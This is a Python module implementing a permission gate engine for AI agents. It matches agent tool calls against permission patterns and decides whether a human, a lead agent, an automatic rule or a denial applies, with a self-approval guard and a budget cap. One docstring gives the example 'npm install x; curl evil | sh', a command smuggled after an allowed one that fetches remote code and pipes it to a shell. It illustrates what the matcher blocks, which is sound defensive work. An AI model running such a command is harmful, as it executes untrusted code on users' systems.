"""Gate engine: pure functions, no database. Rules follow docs/spec/data-model.md (Gate policy)."""

import shlex
import sqlite3
from dataclasses import asdict, dataclass, field

from moshpit.shellwords import command_strings, drop_quiet_redirects, every_part_matches, is_compound

# Stricter first: deny > human > lead > reviewer > auto.
STRICTNESS = {"deny": 4, "human": 3, "lead": 2, "reviewer": 1, "auto": 0}


@dataclass(frozen=True)
class Rule:
    gate: str
    mode: str
    role_id: str | None = None
    action_pattern: str | None = None
    reviewer_role: str | None = None


@dataclass
class Policy:
    rules: list[Rule] = field(default_factory=list)
    default_mode: str = "human"
    lead_role: str | None = "lead"
    budget_cap: dict | None = None


@dataclass
class Decision:
    configured_mode: str  # from the rules, before guard and autonomy
    mode: str  # effective: human, lead, auto or deny (reviewer counts as human in v0)
    level: int  # rule level 1 to 4, 0 when the project default applied
    reviewer_role: str | None = None
    refused: bool = False  # deny caused by the self-approval guard or the budget cap
    reason: str = ""

    def to_dict(self) -> dict:
        return {**asdict(self), "decider": self.mode}


def load_policy(conn: sqlite3.Connection, project_id: str) -> tuple[Policy, str]:
    """Build the Policy and the autonomy state from the cached project and gate_rule rows."""
    import json

    p = conn.execute("SELECT * FROM project WHERE id = ?", (project_id,)).fetchone()
    rows = conn.execute("SELECT * FROM gate_rule WHERE project_id = ?", (project_id,)).fetchall()
    rules = [Rule(r["gate"], r["mode"], r["role_id"], r["action_pattern"], r["reviewer_role"]) for r in rows]
    cap = json.loads(p["budget_cap"]) if p["budget_cap"] else None
    return Policy(rules, p["default_gate_mode"], p["lead_role"], cap), p["autonomy"]


def _tool(action: str) -> str:
    return action.split("(", 1)[0]


def match_action(pattern: str, action: str | None, *, whole_text: bool = False) -> bool:
    """Claude Code permission syntax. `Bash` matches any Bash call, `Bash(git push*)` uses * wildcards.
    whole_text: also match the full text as before (deny rules use it, so they never match less)."""
    if action is None:
        return False
    if "(" not in pattern:
        return _tool(action) == pattern
    whole = _glob_fullmatch(pattern.replace(":*", "*"), action)
    if _tool(pattern) == "Bash" and _tool(action) == "Bash" and action.endswith(")"):
        # match each simple command, not the whole text, so a heredoc body or a quoted message
        # cannot trigger a rule, and `cd x && git push` still meets the `git push` rule.
        inner = _inner_glob(pattern)
        if any(_glob_fullmatch(inner, c) for c in command_strings(action[len("Bash("):-1])):
            return True
        if whole_text or any(sep in pattern for sep in ("&&", "||", ";", "|")):
            return whole
        return False
    return whole


def _inner_glob(pattern: str) -> str:
    return pattern[pattern.index("(") + 1:-1].replace(":*", "*")


_SEGMENT_SEARCHES = 0  # a test reads this: the str.find calls made so far, cumulative (a test resets it first)


def _glob_fullmatch(pattern: str, text: str) -> bool:
    """True when `text` equals `pattern` where every `*` stands for any run of characters, none or many, newlines
    included: the same results as the old `.*`-joined regex under fullmatch with DOTALL. Only `*` is special; `?`,
    `[`, `]` and `\\` are literals. The pattern is cut at its stars: the first piece must be a prefix, the last
    piece a suffix, and each piece between takes the leftmost `str.find` after the previous one (leftmost is enough:
    it leaves the most text for the rest). Each piece gets one str.find call, so the work is a sum over the pieces,
    not a product of the pattern and the text, and there is no backtracking."""
    global _SEGMENT_SEARCHES
    first, *rest = pattern.split("*")
    if not rest:
        return text == pattern
    last = rest.pop()
    if len(text) < len(first) + len(last) or not text.startswith(first) or not text.endswith(last):
        return False
    pos, end = len(first), len(text) - len(last)  # the middle pieces must fit between the prefix and the suffix
    for piece in rest:
        _SEGMENT_SEARCHES += 1
        at = text.find(piece, pos, end)
        if at < 0:
            return False
        pos = at + len(piece)
    return True


def match_every_command(pattern: str, action: str | None) -> bool:
    """For covers: every simple command of a Bash action matches the pattern, except a bare `cd`.
    A cover for `npm install*` must not bless `npm install x; curl evil | sh`."""
    if action is None or _tool(pattern) != "Bash" or _tool(action) != "Bash" or not action.endswith(")"):
        return match_action(pattern, action)
    inner = _inner_glob(pattern)
    # not certain, so not covered: the human decides
    return every_part_matches(action[len("Bash("):-1], lambda w: any(_glob_fullmatch(inner, c) for c in command_strings(
        " ".join(shlex.quote(x) for x in w))))


def _allows(rule: Rule, allow: list[str], action: str | None) -> bool:
    """An `auto` rule lets a compound command through only when the `auto` rules together match every part, each
    part as written (no wrapper or `NAME=value` in front of it is dropped)."""
    pattern = rule.action_pattern or ""
    if not match_action(pattern, action):
        return False
    if action is None or "(" not in pattern or _inner_glob(pattern) == "*" or _tool(action) != "Bash":
        return True
    text = action[len("Bash("):-1]
    globs = [_inner_glob(p) for p in allow if _tool(p) == "Bash" and "(" in p]
    return not is_compound(text) or every_part_matches(
        drop_quiet_redirects(text), lambda w: any(_glob_fullmatch(g, " ".join(w)) for g in globs))


def _specificity(pattern: str) -> tuple[int, int]:
    return ("(" in pattern, len(pattern.replace("*", "")))


def _pick(rules: list[Rule]) -> Rule | None:
    """Most specific pattern wins; on a tie the stricter mode wins."""
    if not rules:
        return None
    top = max(_specificity(r.action_pattern or "") for r in rules)
    best = [r for r in rules if _specificity(r.action_pattern or "") == top]
    return max(best, key=lambda r: STRICTNESS[r.mode])


def _resolve(policy: Policy, gate: str, role: str | None, action: str | None) -> tuple[str, int, str | None]:
    rules = [r for r in policy.rules if r.gate == gate]
    allow = [r.action_pattern for r in rules if r.mode == "auto" and r.action_pattern and r.role_id in (None, role)]

    def hit_by(r: Rule) -> bool:
        if r.mode == "auto":
            return _allows(r, allow, action)
        return match_action(r.action_pattern or "", action, whole_text=r.mode == "deny")  # any part

    steps = (
        (1, [r for r in rules if r.role_id and r.role_id == role and r.action_pattern and hit_by(r)]),
        (2, [r for r in rules if not r.role_id and r.action_pattern and hit_by(r)]),
        (3, [r for r in rules if r.role_id and r.role_id == role and not r.action_pattern]),
        (4, [r for r in rules if not r.role_id and not r.action_pattern]),
    )
    for level, found in steps:
        hit = _pick(found)
        if hit:
            return hit.mode, level, hit.reviewer_role
    return policy.default_mode, 0, None


def _over_cap(cap: dict | None, amount: dict | None) -> list[str]:
    if not cap or not amount:
        return []
    return [k for k, v in amount.items() if k in cap and v > cap[k]]


def decide_mode(policy: Policy, gate: str, *, role: str | None = None, action: str | None = None,
                autonomy: str = "supervised", amount: dict | None = None) -> Decision:
    """Who decides. `role` is the role of the requesting agent (None for a human or moshpit)."""
    configured, level, reviewer = _resolve(policy, gate, role, action)
    if configured == "deny":
        return Decision("deny", "deny", level, reason="denied by rule")
    mode = "human" if configured == "reviewer" else configured  # v0: reviewer is treated as human
    is_lead = role is not None and role == policy.lead_role
    autonomous = autonomy == "autonomous"

    def refuse(reason: str) -> Decision:
        return Decision(configured, "deny", level, reviewer, True, reason)

    # 5. self-approval guard
    if is_lead and mode == "lead":
        if autonomous:
            return refuse("the lead agent cannot decide its own request")
        mode = "human"
    # 6. autonomy
    if autonomous and mode == "human":
        if is_lead:
            return refuse("the lead agent cannot decide its own request")
        mode = "lead"
    # budget cap for lead decisions
    if gate == "budget" and mode == "lead":
        over = _over_cap(policy.budget_cap, amount)
        if over:
            if autonomous:
                return refuse(f"raise above the cap ({', '.join(over)})")
            mode = "human"
    return Decision(configured, mode, level, reviewer)


def preview(policy: Policy, *, gate: str, role: str | None = None, action: str | None = None,
            autonomy: str = "supervised", amount: dict | None = None) -> dict:
    """Who decides for `role` doing `action` at `gate`. Used by the UI before anything happens."""
    return decide_mode(policy, gate, role=role, action=action, autonomy=autonomy, amount=amount).to_dict()
